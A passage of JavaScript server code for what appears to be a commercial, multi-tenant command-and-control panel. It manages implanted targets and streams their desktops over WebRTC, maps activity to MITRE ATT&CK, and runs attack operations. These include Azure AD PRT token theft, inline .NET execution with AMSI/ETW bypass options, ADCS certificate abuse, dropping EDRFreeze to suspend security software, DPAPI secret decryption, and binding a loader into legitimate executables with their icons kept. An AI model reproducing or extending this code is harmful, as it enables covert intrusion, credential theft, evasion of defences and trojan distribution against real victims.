  { id: 'T1071.004', name: 'DNS', name_pt: 'DNS', tactic: 'Command and Control', re: [/^doh_/] },
  { id: 'T1560', name: 'Archive Collected Data', name_pt: 'Arquivamento de dados coletados', tactic: 'Collection', re: [/^collect$/] },
  { id: 'T1529', name: 'System Shutdown/Reboot', name_pt: 'Desligamento/reinicialização do sistema', tactic: 'Impact', re: [/^power$/] },
  { id: 'T1204.001', name: 'User Execution: Malicious Link', name_pt: 'Execução do usuário: link malicioso', tactic: 'Execution', re: [/^open_url$/] },
];
const EVENT_TECHNIQUES = [
  { id: 'T1204.002', name: 'User Execution: Malicious File', name_pt: 'Execução do usuário: arquivo malicioso', tactic: 'Execution', re: [/^(abertura|reabertura)$/] },
  { id: 'T1078', name: 'Valid Accounts', name_pt: 'Contas válidas', tactic: 'Initial Access', re: [/^(login|login_bloqueado)$/] },
  { id: 'T1110', name: 'Brute Force', name_pt: 'Força bruta', tactic: 'Credential Access', re: [/^login_falhou$/] },
  { id: 'T1090', name: 'Proxy', name_pt: 'Proxy', tactic: 'Command and Control', re: [/^(proxy_pedido|proxy_alvo|socks_pronto|pivot)/] },
  { id: 'T1071', name: 'Application Layer Protocol', name_pt: 'Protocolo de camada de aplicação', tactic: 'Command and Control', re: [/^rendezvous/] },
];

function command_technique(type) {
  const value = String(type || '').toLowerCase();
  for (const tech of TECHNIQUES) if (tech.re.some((rx) => rx.test(value))) return tech;
  return null;
}
function event_technique(kind) {
  const value = String(kind || '').toLowerCase();
  for (const tech of EVENT_TECHNIQUES) if (tech.re.some((rx) => rx.test(value))) return tech;
  return null;
}
function public_technique(tech) {
  return tech ? { id: tech.id, name: tech.name, name_pt: tech.name_pt, tactic: tech.tactic } : null;
}
function scope_label(view) {
  if (view.tenant_id === null) return 'Todos os logins (root)';
  try {
    const row = db.prepare('SELECT name FROM tenants WHERE id = ?').get(view.tenant_id);
    if (row) return 'Login ' + row.name + ' (' + view.tenant_id + ')';
  } catch { /* ignora */ }
  return 'Login ' + view.tenant_id;
}
function scoped_commands(view, limit = 20000) {
  const allowed = view.tenant_id === null ? null : new Set(scoped_agents(view).map((row) => row.id));
  const rows = db.prepare('SELECT id, agent_id, type, created_at, delivered_at, result_at, result FROM commands ORDER BY created_at DESC LIMIT ?').all(limit);
  return rows.filter((row) => !allowed || allowed.has(row.agent_id));
}
function scoped_events(view, limit = 20000) {
  const allowed = view.tenant_id === null ? null : new Set(scoped_agents(view).map((row) => row.id));
  const rows = db.prepare('SELECT id, kind, agent_id, detail, created_at FROM events ORDER BY created_at DESC LIMIT ?').all(limit);
  return rows.filter((row) => !allowed || !row.agent_id || allowed.has(row.agent_id));
}
function command_result_summary(row) {
  if (row.result === null || row.result === undefined) return 'pendente';
  try {
    const parsed = JSON.parse(row.result);
    if (parsed && typeof parsed === 'object') return parsed.ok ? 'ok' : ('erro: ' + String(parsed.error || 'falhou').slice(0, 120));
    return String(parsed).slice(0, 120);
  } catch { return String(row.result).slice(0, 120); }
}
function build_timeline(view, limit = 300, onlyAgent = '') {
  const agentMap = new Map(db.prepare('SELECT id, name FROM agents').all().map((row) => [row.id, row.name || row.id]));
  const entries = [];
  const commandRows = scoped_commands(view).filter((row) => !onlyAgent || row.agent_id === onlyAgent);
  for (const row of commandRows) {
    const tech = command_technique(row.type);
    entries.push({
      id: row.id, source: 'command', kind: row.type, detail: command_result_summary(row),
      agent_id: row.agent_id || '', agent_name: agentMap.get(row.agent_id) || '',
      at_ms: Number(row.created_at), at: iso(row.created_at),
      finished_at: row.result_at ? iso(row.result_at) : '', technique: public_technique(tech),
    });
  }
  const eventRows = scoped_events(view).filter((row) => row.kind !== 'comando' && (!onlyAgent || row.agent_id === onlyAgent));
  for (const row of eventRows) {
    const tech = event_technique(row.kind);
    entries.push({
      id: 'e' + row.id, source: 'event', kind: row.kind, detail: String(row.detail || '').slice(0, 500),
      agent_id: row.agent_id || '', agent_name: agentMap.get(row.agent_id) || '',
      at_ms: Number(row.created_at), at: iso(row.created_at), finished_at: '',
      technique: public_technique(tech),
    });
  }
  entries.sort((a, b) => b.at_ms - a.at_ms);
  return { generated_at: new Date().toISOString(), scope: scope_label(view), total: entries.length, entries: entries.slice(0, limit) };
}
function handle_timeline(req, res, url) {
  const view = req.view || { tenant_id: null };
  const onlyAgent = String(url.searchParams.get('agent') || '').trim();
  if (onlyAgent && !owns_agent(view, onlyAgent)) return json_response(res, 404, { ok: false, error: 'alvo nao encontrado' });
  const limit = Math.max(1, Math.min(Number(url.searchParams.get('limit') || 300), 1000));
  json_response(res, 200, { ok: true, ...build_timeline(view, limit, onlyAgent) });
}
function build_mitre(view) {
  const agentMap = new Map(db.prepare('SELECT id, name FROM agents').all().map((row) => [row.id, row.name || row.id]));
  const commands = scoped_commands(view);
  const events = scoped_events(view).filter((row) => row.kind !== 'comando');
  const techniques = new Map();
  const unmapped = new Map();
  const bump = (tech, source, row) => {
    let item = techniques.get(tech.id);
    if (!item) {
      item = { id: tech.id, name: tech.name, name_pt: tech.name_pt, tactic: tech.tactic,
        count: 0, command_count: 0, event_count: 0, types: new Set(), agents: new Set(),
        first_at: Number(row.created_at), last_at: Number(row.created_at), last_agent: row.agent_id || '' };
      techniques.set(tech.id, item);
    }
    item.count += 1;
    if (source === 'command') item.command_count += 1; else item.event_count += 1;
    if (row.type) item.types.add(row.type);
    if (row.agent_id) item.agents.add(row.agent_id);
    item.first_at = Math.min(item.first_at, Number(row.created_at));
    item.last_at = Math.max(item.last_at, Number(row.created_at));
    if (Number(row.created_at) >= item.last_at) item.last_agent = row.agent_id || item.last_agent;
  };
  for (const row of commands) {
    const tech = command_technique(row.type);
    if (!tech) {
      const key = String(row.type || '?');
      unmapped.set(key, (unmapped.get(key) || 0) + 1);
      continue;
    }
    bump(tech, 'command', row);
  }
  for (const row of events) {
    const tech = event_technique(row.kind);
    if (tech) bump(tech, 'event', row);
  }
  const publicTechniques = [...techniques.values()].map((item) => ({
    id: item.id, name: item.name, name_pt: item.name_pt, tactic: item.tactic,
    count: item.count, command_count: item.command_count, event_count: item.event_count,
    command_types: [...item.types].sort(),
    agents: [...item.agents].map((id) => ({ id, name: agentMap.get(id) || id })),
    first_at: iso(item.first_at), last_at: iso(item.last_at), last_agent: item.last_agent,
  })).sort((a, b) => {
    const ai = TACTIC_ORDER.indexOf(a.tactic); const bi = TACTIC_ORDER.indexOf(b.tactic);
    return (ai === -1 ? 99 : ai) - (bi === -1 ? 99 : bi) || b.count - a.count || a.id.localeCompare(b.id);
  });
  const tacticMap = new Map();
  for (const item of publicTechniques) {
    if (!tacticMap.has(item.tactic)) tacticMap.set(item.tactic, { tactic: item.tactic, count: 0, techniques: [] });
    const group = tacticMap.get(item.tactic);
    group.count += item.count;
    group.techniques.push({ id: item.id, name: item.name, name_pt: item.name_pt, count: item.count });
  }
  const tactics = [...tacticMap.values()].sort((a, b) => {
    const ai = TACTIC_ORDER.indexOf(a.tactic); const bi = TACTIC_ORDER.indexOf(b.tactic);
    return (ai === -1 ? 99 : ai) - (bi === -1 ? 99 : bi) || b.count - a.count;
  });
  return {
    generated_at: new Date().toISOString(), scope: scope_label(view),
    total_commands: commands.length, total_events: events.length,
    techniques: publicTechniques, tactics,
    unmapped: [...unmapped.entries()].map(([type, count]) => ({ type, count })).sort((a, b) => b.count - a.count),
    disclaimer: 'Mapeamento heuristico por tipo de comando/evento; revise antes de usar como evidencia formal.',
  };
}
function handle_mitre(req, res) {
  json_response(res, 200, { ok: true, ...build_mitre(req.view || { tenant_id: null }) });
}
function esc_html(value) {
  return String(value === null || value === undefined ? '' : value).replace(/[&<>"']/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[ch]));
}
function handle_mitre_html(req, res) {
  const view = req.view || { tenant_id: null };
  const report = build_mitre(view);
  const timeline = build_timeline(view, 100);
  const rows = report.techniques.map((t) => `<tr><td>${esc_html(t.tactic)}</td><td class="mono">${esc_html(t.id)}</td><td>${esc_html(t.name_pt)}<div class="sub">${esc_html(t.name)}</div></td><td>${t.count}</td><td>${t.command_count}</td><td>${t.event_count}</td><td>${esc_html(t.command_types.join(', '))}</td><td>${esc_html(t.agents.map((a) => a.name).join(', '))}</td><td>${esc_html(t.last_at)}</td></tr>`).join('');
  const timelineRows = timeline.entries.map((e) => `<tr><td>${esc_html(e.at)}</td><td>${esc_html(e.source)}</td><td class="mono">${esc_html(e.technique ? e.technique.id : '')}</td><td>${esc_html(e.agent_name || e.agent_id)}</td><td>${esc_html(e.kind)}</td><td>${esc_html(e.detail)}</td></tr>`).join('');
  const html = `<!doctype html><html lang="pt-BR"><head><meta charset="utf-8"><title>2PLAYERS - Relatorio MITRE ATT&CK</title>
<style>body{font:14px/1.5 system-ui,sans-serif;background:#f8fafc;color:#0f172a;margin:32px}h1{margin:0 0 4px}h2{margin-top:28px}.sub{color:#64748b;font-size:11px}.meta{color:#475569;margin-bottom:18px}.cards{display:flex;gap:12px;flex-wrap:wrap}.card{border:1px solid #cbd5e1;border-radius:10px;padding:12px 16px;background:#fff;min-width:150px}.card b{font-size:24px;display:block}table{border-collapse:collapse;width:100%;background:#fff;font-size:12px}th,td{border:1px solid #cbd5e1;padding:7px 8px;text-align:left;vertical-align:top}th{background:#e2e8f0}.mono{font-family:Consolas,monospace}.note{margin-top:24px;color:#475569;font-size:12px}@media print{body{margin:12mm}h2{page-break-after:avoid}tr{page-break-inside:avoid}}</style>
</head><body>
<h1>2PLAYERS - Relatorio MITRE ATT&CK</h1>
<div class="meta">Escopo: ${esc_html(report.scope)} &middot; Gerado em ${esc_html(report.generated_at)}</div>
<div class="cards"><div class="card"><b>${report.techniques.length}</b>tecnicas observadas</div><div class="card"><b>${report.total_commands}</b>comandos</div><div class="card"><b>${report.total_events}</b>eventos</div><div class="card"><b>${report.unmapped.length}</b>tipos sem tecnica</div></div>
<h2>Tecnicas</h2><table><thead><tr><th>Tatica</th><th>ID</th><th>Tecnica</th><th>Total</th><th>Comandos</th><th>Eventos</th><th>Tipos</th><th>Alvos</th><th>Ultimo</th></tr></thead><tbody>${rows || '<tr><td colspan="9">Nenhuma tecnica observada.</td></tr>'}</tbody></table>
<h2>Linha do tempo (ultimos ${timeline.entries.length} registros)</h2><table><thead><tr><th>Quando</th><th>Origem</th><th>Tecnica</th><th>Alvo</th><th>Tipo</th><th>Detalhe</th></tr></thead><tbody>${timelineRows || '<tr><td colspan="6">Nenhum registro.</td></tr>'}</tbody></table>
<div class="note">${esc_html(report.disclaimer)}</div>
</body></html>`;
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
  res.end(html);
}

// ------------------------------------------------------- WebRTC desktop
// O agente continua mandando JPEG pelo canal atual; o servidor faz o papel de
// peer WebRTC e entrega video/input por um DataChannel ao navegador.
const RTC_SESSIONS = new Set();
async function handle_rtc_offer(req, res) {
  const view = req.view || { tenant_id: null };
  let body;
  try { body = await read_json(req); } catch { return json_response(res, 400, { ok: false, error: 'json invalido' }); }
  const client = String(body.client || '');
  if (!client || !owns_agent(view, client)) return json_response(res, 404, { ok: false, error: 'alvo nao encontrado' });
  if (String(body.type || '') !== 'offer' || typeof body.sdp !== 'string' || body.sdp.length < 20) {
    return json_response(res, 400, { ok: false, error: 'offer invalido' });
  }
  let werift;
  try { werift = await import('werift'); }
  catch (error) { return json_response(res, 503, { ok: false, error: 'werift indisponivel: ' + String(error && error.message ? error.message : error).slice(0, 160) }); }
  const { RTCPeerConnection } = werift;
  const pc = new RTCPeerConnection({
    iceServers: [{ urls: ['stun:stun.l.google.com:19302', 'stun:stun.cloudflare.com:3478'] }],
    icePortRange: [50000, 50100],
  });
  const session = { client, pc, dc: null, detach: null, closed: false };
  const cleanup = () => {
    if (session.closed) return;
    session.closed = true;
    if (session.detach) { try { session.detach(); } catch { /* ignora */ } session.detach = null; }
    RTC_SESSIONS.delete(session);
    try { pc.close(); } catch { /* ignora */ }
  };
  RTC_SESSIONS.add(session);
  pc.onDataChannel.subscribe((channel) => {
    if (session.dc) return;
    session.dc = channel;
    log_event('rtc_dc', client, 'aberto readyState=' + String(channel.readyState));
    channel.onopen = () => log_event('rtc_dc_open', client, String(channel.readyState));
    try {
      session.detach = STREAM.attach_rtc(client, {
      onFrame: (frame) => {
        if (!session.frame_logged) {
          session.frame_logged = true;
          log_event('rtc_frame', client, 'state=' + String(session.dc && session.dc.readyState) +
            ' max=' + String(frame.data && frame.data.length));
        }
        if (!session.dc || session.dc.readyState !== 'open') return;
        if (session.dc.bufferedAmount > 2 * 1024 * 1024) return;
        try { session.dc.send(frame.data); } catch { /* ignora */ }
      },
      onStat: (stat) => {
        if (!session.dc || session.dc.readyState !== 'open') return;
        try { session.dc.send(JSON.stringify(stat)); } catch { /* ignora */ }
      },
      });
      log_event('rtc_attach', client, 'anexado ao stream');
    } catch (error) {
      log_event('rtc_attach_erro', client, String(error && error.message ? error.message : error).slice(0, 180));
    }
    channel.onMessage.subscribe((message) => {
      if (typeof message !== 'string') return;
      let msg = null;
      try { msg = JSON.parse(message); } catch { return; }
      if (!msg) return;
      if (msg.t === 'in') {
        const type = String(msg.type || '');
        if (!type) return;
        STREAM.send_viewer_input(client, type, msg.payload && typeof msg.payload === 'object' ? msg.payload : {});
        return;
      }
      if (msg.t === 'quality' || msg.t === 'fps' || msg.t === 'scale' || msg.t === 'monitor') {
        STREAM.set_viewer_config(client, msg);
      }
    });
    channel.onclose = () => { log_event('rtc_dc_close', client, ''); cleanup(); };
  });
  pc.connectionStateChange.subscribe((state) => {
    log_event('rtc_pc', client, state);
    if (state === 'failed' || state === 'closed') cleanup();
  });
  try {
    await pc.setRemoteDescription({ type: 'offer', sdp: body.sdp });
    const answer = await pc.createAnswer();
    await pc.setLocalDescription(answer);
    const local = pc.localDescription;
    json_response(res, 200, { ok: true, type: local.type, sdp: local.sdp, session: RTC_SESSIONS.size });
  } catch (error) {
    cleanup();
    json_response(res, 500, { ok: false, error: 'webrtc falhou: ' + String(error && error.message ? error.message : error).slice(0, 220) });
  }
}

// ---------------------------------------------------------------- arsenal ops
// BOFs / ferramentas sao empacotados pelo servidor (nao pelo operador). O
// prefixo de 4 bytes do frame BOF e obrigatorio: BeaconDataParse salta esse
// prefixo antes de ler o primeiro campo.

function ops_bof_file(name) {
  const file = path.join(OPS_BOF_DIR, name);
  return fs.readFileSync(file).toString('base64');
}

function ops_utf8(value) {
  const data = Buffer.from(String(value ?? ''), 'utf8');
  const head = Buffer.alloc(4);
  head.writeUInt32LE(data.length + 1, 0);
  return Buffer.concat([head, data, Buffer.from([0])]);
}

function ops_utf16(value) {
  const data = Buffer.from(String(value ?? ''), 'utf16le');
  const head = Buffer.alloc(4);
  head.writeUInt32LE(data.length + 2, 0);
  return Buffer.concat([head, data, Buffer.alloc(2)]);
}

function ops_int(value) {
  const buf = Buffer.alloc(4);
  buf.writeInt32LE(Number(value) | 0, 0);
  return buf;
}

function ops_short(value) {
  const buf = Buffer.alloc(2);
  buf.writeInt16LE(Number(value) ? 1 : 0, 0);
  return buf;
}

function ops_blob(buffer) {
  const head = Buffer.alloc(4);
  head.writeUInt32LE(buffer.length, 0);
  return Buffer.concat([head, buffer]);
}

function ops_frame(fields) {
  const head = Buffer.alloc(4);
  head.writeUInt32LE(fields.length, 0);
  return Buffer.concat([head, fields]);
}

function ops_exec(file, args, timeout = 30000) {
  return new Promise((resolve) => {
    if (!fs.existsSync(file)) {
      resolve({ ok: false, code: -1, stdout: '', stderr: 'ferramenta ausente: ' + file });
      return;
    }
    execFile(file, args, {
      timeout,
      maxBuffer: 16 * 1024 * 1024,
      cwd: process.cwd(),
      windowsHide: true,
    }, (error, stdout, stderr) => {
      resolve({
        ok: !error,
        code: error ? (error.code ?? -1) : 0,
        timedout: Boolean(error && error.killed),
        stdout: String(stdout || ''),
        stderr: String(stderr || ''),
      });
    });
  });
}

function ops_queue(client, type, payload, offsetMs = 0) {
  const id = `${Date.now().toString(36)}-${crypto.randomBytes(3).toString('hex')}`;
  const now = Date.now() + offsetMs;
  sql.command_add.run(id, client, type, JSON.stringify(payload || {}), now, now + CONFIG.command_ttl_ms);
  log_event('comando', client, type);
  return id;
}

function ops_require_agent(req, res, client) {
  if (req.view && req.view.role === 'viewer') {
    json_response(res, 403, { ok: false, error: 'somente leitura' });
    return false;
  }
  if (!client || !owns_agent(req.view || { tenant_id: null }, client)) {
    json_response(res, 404, { ok: false, error: 'alvo nao encontrado' });
    return false;
  }
  return true;
}

async function handle_prt_init(req, res) {
  const body = await read_json(req);
  const client = String(body.client || '');
  if (!ops_require_agent(req, res, client)) return;
  const result = await ops_exec(OPS_ROADRECON, ['auth', '--prt-init'], 30000);
  if (!result.ok) {
    return json_response(res, 502, {
      ok: false,
      error: 'roadrecon auth --prt-init falhou',
      detail: String(result.stderr || result.stdout || '').slice(-1200),
    });
  }
  const nonce = (result.stdout.match(/ROADtoken:\s*(\S+)/i) || [])[1]
    || (result.stdout.match(/Requested nonce[^\n]*:\s*(\S+)/i) || [])[1]
    || '';
  if (!nonce) return json_response(res, 502, { ok: false, error: 'nonce vazio', detail: result.stdout.slice(-800) });
  let bof_b64;
  try {
    bof_b64 = ops_bof_file('aadprt.x64.o');
  } catch (error) {
    return json_response(res, 503, { ok: false, error: 'aadprt.x64.o ausente no servidor' });
  }
  log_event('prt_init', client, 'nonce emitido');
  json_response(res, 200, {
    ok: true,
    bof_b64,
    args_hex: ops_frame(ops_utf16(nonce)).toString('hex'),
  });
}

async function handle_prt_exchange(req, res) {
  const body = await read_json(req);
  const client = String(body.client || '');
  const cookie = String(body.cookie || '').trim();
  if (!ops_require_agent(req, res, client)) return;
  if (!cookie) return json_response(res, 400, { ok: false, error: 'cookie vazio' });
  if (cookie.length > 32768) return json_response(res, 400, { ok: false, error: 'cookie grande demais' });
  const args = ['auth', '--prt-cookie', cookie];
  if (body.tenant) args.push('--tenant', String(body.tenant));
  const result = await ops_exec(OPS_ROADRECON, args, 120000);
  if (!result.ok) {
    return json_response(res, 502, {
      ok: false,
      error: 'roadrecon auth --prt-cookie falhou',
      detail: String(result.stderr || result.stdout || '').slice(-2000),
    });
  }
  log_event('prt_exchange', client, 'prt trocado por um operador');
  json_response(res, 200, { ok: true, output: result.stdout.slice(0, 65536) });
}

async function handle_ops_assembly(req, res) {
  const body = await read_json(req);
  const client = String(body.client || '');
  if (!ops_require_agent(req, res, client)) return;
  const raw = Buffer.from(String(body.assembly_b64 || ''), 'base64');
  if (raw.length < 512 || raw.length > 8 * 1024 * 1024 || raw[0] !== 0x4d || raw[1] !== 0x5a) {
    return json_response(res, 400, { ok: false, error: 'assembly .NET (.exe/.dll) invalido ou >8MB' });
  }
  let bof_b64;
  try {
    bof_b64 = ops_bof_file('inlineExecute-Assemblyx64.o');
  } catch (error) {
    return json_response(res, 503, { ok: false, error: 'inlineExecute-Assemblyx64.o ausente no servidor' });
  }
  const entryPoint = body.main === true || body.main === 1 ? 0 : 1;
  const pipe = '2p' + crypto.randomBytes(6).toString('hex');
  const fields = Buffer.concat([
    ops_utf8(body.appdomain || '2pDomain'),
    ops_int(body.amsi ? 1 : 0),
    ops_int(body.etw ? 1 : 0),
    ops_int(body.revert_etw ? 1 : 0),
    ops_int(0), // mailslot desligado; usa named pipe
    ops_int(entryPoint),
    ops_utf8('2pSlot'),
    ops_utf8(pipe),
    ops_utf8(String(body.args ?? '')),
    ops_int(raw.length),
    ops_blob(raw),
  ]);
  const id = ops_queue(client, 'bof', { bof_b64, args_hex: ops_frame(fields).toString('hex') });
  json_response(res, 200, { ok: true, request_id: id, pipe, entry_point: entryPoint === 0 ? 'Main()' : 'Main(string[])' });
}

async function handle_ops_adcs(req, res) {
  const body = await read_json(req);
  const client = String(body.client || '');
  if (!ops_require_agent(req, res, client)) return;
  if (!String(body.ca || '').trim()) return json_response(res, 400, { ok: false, error: 'CA obrigatoria' });
  let bof_b64;
  try {
    bof_b64 = ops_bof_file('adcs_request.x64.o');
  } catch (error) {
    return json_response(res, 503, { ok: false, error: 'adcs_request.x64.o ausente no servidor' });
  }
  const fields = Buffer.concat([
    ops_utf16(body.ca || ''),
    ops_utf16(body.template || ''),
    ops_utf16(body.subject || ''),
    ops_utf16(body.altname || ''),
    ops_utf16(body.alturl || ''),
    ops_short(body.install),
    ops_short(body.machine),
    ops_short(body.add_app_policy),
    ops_short(body.dns),
  ]);
  const id = ops_queue(client, 'bof', { bof_b64, args_hex: ops_frame(fields).toString('hex') });
  json_response(res, 200, { ok: true, request_id: id });
}

async function handle_ops_edrfreeze(req, res) {
  const body = await read_json(req);
  const client = String(body.client || '');
  if (!ops_require_agent(req, res, client)) return;
  const pid = Number(body.pid);
  const sleep = Number(body.sleep_ms || 3000);
  if (!Number.isInteger(pid) || pid <= 0 || pid > 0x7fffffff) {
    return json_response(res, 400, { ok: false, error: 'PID invalido' });
  }
  if (!Number.isFinite(sleep) || sleep < 500 || sleep > 60000) {
    return json_response(res, 400, { ok: false, error: 'sleep_ms deve ficar entre 500 e 60000' });
  }
  const tool = path.join(DATA_DIR, 'tools', 'EDRFreeze-msvc.exe');
  if (!fs.existsSync(tool)) return json_response(res, 503, { ok: false, error: 'EDRFreeze-msvc.exe ausente no servidor' });
  const b64 = fs.readFileSync(tool).toString('base64');
  // Public: o caminho usado no laboratorio (exclusao do Defender). ProgramData
  // funcionou para escrita, mas o ASR/AV lab bloqueou a execucao.
  const pathWin = 'C:\\Users\\Public\\EDRFreeze.exe';
  const writeId = ops_queue(client, 'fs_write', { path: pathWin, data: b64 }, 0);
  const runId = ops_queue(client, 'shell_raw', {
    command: `"${pathWin}" ${pid} ${Math.round(sleep)}`,
    timeout: Math.round(sleep) + 8000,
  }, 3);
  log_event('edr_freeze', client, `pid=${pid} sleep=${Math.round(sleep)}ms`);
  json_response(res, 200, { ok: true, request_id: runId, write_request_id: writeId, path: pathWin });
}

function clone_safe_name(value) {
  let name = String(value || 'app.exe').replace(/^.*[\\/]/, '');
  name = name.replace(/[<>:"/\\|?*\x00-\x1f]/g, '_').trim().replace(/[. ]+$/, '');
  if (!name) name = 'app.exe';
  if (!/\.exe$/i.test(name)) name += '.exe';
  if (name.length > 160) name = name.slice(0, 156) + '.exe';
  return name;
}

async function build_clone_buffer(original, loader, filename) {
  // Binder v2: entrada PE + stub + loader. O original roda no lugar, sem temp.
  // Se o PE nao for x64/PE32+ ou nao houver espaco no header, cai no wrapper.
  let binderError = null;
  const peHeader = original.readUInt32LE(0x3c);
  const machine = peHeader + 4 + 2 <= original.length ? original.readUInt16LE(peHeader + 4) : 0;
  if (machine === 0x014c && fs.existsSync(CLONE_BINDER_STUB32)) {
    try {
      const bound = bindExe32(original, loader, fs.readFileSync(CLONE_BINDER_STUB32));
      return { buffer: bound.exe, mode: bound.mode };
    } catch (error) {
      binderError = error && error.message ? error.message : String(error);
    }
  } else if (fs.existsSync(CLONE_BINDER_STUB)) {
    try {
      const configTail = extractConfigTail(loader);
      const bound = bindExe(original, loader, fs.readFileSync(CLONE_BINDER_STUB), { configTail });
      return { buffer: bound.exe, mode: bound.mode };
    } catch (error) {
      binderError = error && error.message ? error.message : String(error);
    }
  }
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), '2p-clone-'));
  try {
    if (!fs.existsSync(CLONE_WRAPPER_OBJ)) {
      throw new Error('wrapper.o ausente no servidor' + (binderError ? ' / binder: ' + binderError : ''));
    }
    const originalPath = path.join(tmp, 'original.exe');
    fs.writeFileSync(originalPath, original);

    let iconObj = null;
    const icoPath = path.join(tmp, 'icon.ico');
    const extracted = await ops_exec(CLONE_WRESTTOOL, ['-x', '-t14', '-o', icoPath, originalPath], 15000);
    if (extracted.ok && fs.existsSync(icoPath) && fs.statSync(icoPath).size > 0) {
      const rcPath = path.join(tmp, 'icon.rc');
      fs.writeFileSync(rcPath, '1 ICON "' + icoPath.replace(/\\/g, '/') + '"\n');
      iconObj = path.join(tmp, 'icon.o');
      const compiled = await ops_exec(CLONE_WINDRES, ['-i', rcPath, '-o', iconObj], 30000);
      if (!compiled.ok) iconObj = null;
    }

    const clonePath = path.join(tmp, 'clone.exe');
    const args = ['-municode', '-mwindows', '-static', '-s', CLONE_WRAPPER_OBJ];
    if (iconObj) args.push(iconObj);
    args.push('-o', clonePath);
    const linked = await ops_exec(CLONE_GXX, args, 60000);
    if (!linked.ok) {
      throw new Error('link do clone falhou: ' + String(linked.stderr || linked.stdout || '').slice(-500));
    }
    const wrapper = fs.readFileSync(clonePath);
    const name = Buffer.from(filename, 'utf8');
    const footer = Buffer.alloc(28);
    footer.write('2PCLONE1', 0, 8, 'ascii');
    footer.writeBigUInt64LE(BigInt(original.length), 8);
    footer.writeBigUInt64LE(BigInt(loader.length), 16);
    footer.writeUInt32LE(name.length, 24);
    return { buffer: Buffer.concat([wrapper, original, loader, name, footer]), mode: 'wrapper', binderError };
  } finally {
    try { fs.rmSync(tmp, { recursive: true, force: true }); } catch { /* ignora */ }
  }
}

function run_dpapi_cli(args) {
  return new Promise((resolve, reject) => {
    execFile(DPAPI_OFFLINE_CLI, args, {
      timeout: 20000,
      maxBuffer: 4 * 1024 * 1024,
      windowsHide: true,
    }, (error, stdout, stderr) => {
      if (error) {
        const detail = String(stderr || error.message || 'falha no dpapi_offline').trim();
        reject(new Error(detail.slice(0, 500)));
        return;
      }
      resolve(String(stdout || '').trim());
    });
  });
}

async function handle_dpapi_offline(req, res) {
  const view = req.view;
  if (!view || view.role === 'viewer') {
    return json_response(res, 403, { ok: false, error: 'somente leitura' });
  }
  let body;
  try {
    body = JSON.parse((await read_body(req, 4 * 1024 * 1024)).toString('utf8') || '{}');
  } catch {
    return json_response(res, 400, { ok: false, error: 'json invalido' });
  }
  const password = String(body.password || '');
  const sid = String(body.sid || '').trim();
  if (!password || password.length > 1024) {
    return json_response(res, 400, { ok: false, error: 'informe a senha' });
  }
  if (!/^S-1-5(-[0-9]+)+$/.test(sid)) {
    return json_response(res, 400, { ok: false, error: 'SID invalido' });
  }
  const decode = (text, limit) => {
    if (typeof text !== 'string' || !text.trim()) return null;
    if (text.length > limit * 2) throw new Error('arquivo grande demais');
    const buffer = Buffer.from(text, 'base64');
    if (!buffer.length || buffer.length > limit) throw new Error('arquivo base64 invalido');
    return buffer;
  };
  let masterkey;
  let blob = null;
  try {
    masterkey = decode(body.masterkey_b64, 1024 * 1024);
    blob = body.blob_b64 ? decode(body.blob_b64, 2 * 1024 * 1024) : null;
  } catch (error) {
    return json_response(res, 400, { ok: false, error: String(error.message || error) });
  }
  if (!masterkey) return json_response(res, 400, { ok: false, error: 'envie o arquivo masterkey' });
  let entropyHex = String(body.entropy_hex || '').replace(/\s+/g, '');
  if (entropyHex && (!/^[0-9a-fA-F]+$/.test(entropyHex) || entropyHex.length % 2 !== 0)) {
    return json_response(res, 400, { ok: false, error: 'entropy hex invalido' });
  }
  if (!entropyHex && body.entropy_b64) {
    try {
      const entropy = decode(body.entropy_b64, 1024 * 1024);
      entropyHex = entropy ? entropy.toString('hex') : '';
    } catch {
      return json_response(res, 400, { ok: false, error: 'entropy base64 invalido' });
    }
  }
  const work = fs.mkdtempSync(path.join(os.tmpdir(), '2p-dpapi-'));
  try {
    if (!fs.existsSync(DPAPI_OFFLINE_CLI)) {
      throw new Error('CLI dpapi_offline nao instalada');
    }
    const mkPath = path.join(work, 'masterkey.bin');
    fs.writeFileSync(mkPath, masterkey, { mode: 0o600 });
    const masterkeyHex = await run_dpapi_cli(['mk', mkPath, password, sid]);
    if (!/^[0-9a-fA-F]{128}$/.test(masterkeyHex)) throw new Error('resposta invalida do masterkey');
    if (!blob) {
      return json_response(res, 200, { ok: true, masterkey_hex: masterkeyHex, plaintext: '', encoding: 'none' });
    }
    const blobPath = path.join(work, 'blob.bin');
    fs.writeFileSync(blobPath, blob, { mode: 0o600 });
    const args = ['blob', blobPath, masterkeyHex];
    if (entropyHex) args.push(entropyHex);
    const plaintext = await run_dpapi_cli(args);
    const encoding = /^[0-9a-fA-F]+$/.test(plaintext) && plaintext.length % 2 === 0 ? 'hex' : 'utf8';
    return json_response(res, 200, { ok: true, masterkey_hex: masterkeyHex, plaintext, encoding });
  } catch (error) {
    return json_response(res, 400, { ok: false, error: String(error.message || error) });
  } finally {
    try { fs.rmSync(work, { recursive: true, force: true }); } catch { /* ignorar */ }
  }
}

async function handle_clone(req, res) {
  const view = req.view || { tenant_id: null };
  if (view.role === 'viewer') return json_response(res, 403, { ok: false, error: 'somente leitura' });
  const body = await read_json(req);
  let tenant = null;
  if (view.role === 'root') {
    tenant = body.tenant ? sql.tenant_get.get(String(body.tenant)) : null;
    if (!tenant) return json_response(res, 400, { ok: false, error: 'informe o login/tenant' });
  } else {
    tenant = view.tenant_id ? sql.tenant_get.get(view.tenant_id) : null;
    if (!tenant) return json_response(res, 403, { ok: false, error: 'sem tenant' });
  }
  if (!tenant_active(tenant)) return json_response(res, 403, { ok: false, error: 'assinatura vencida' });

  const original = Buffer.from(String(body.original_b64 || ''), 'base64');
  if (original.length < 1024 || original.length > 32 * 1024 * 1024
      || original[0] !== 0x4d || original[1] !== 0x5a) {
    return json_response(res, 400, { ok: false, error: 'envie um .exe valido (MZ, ate 32MB)' });
  }
  const filename = clone_safe_name(body.filename);
  const serverUrl = runtime.public_url || meta_get('public_url', '') || CONFIG.public_url;
  if (!serverUrl) return json_response(res, 400, { ok: false, error: 'sem URL publica' });
  const built = build_tenant_exe(tenant, serverUrl);
  if (!built.ok) return json_response(res, 500, { ok: false, error: built.error || 'falha ao montar o loader' });
  try {
    const builtClone = await build_clone_buffer(original, built.buffer, filename);
    const clone = builtClone.buffer;
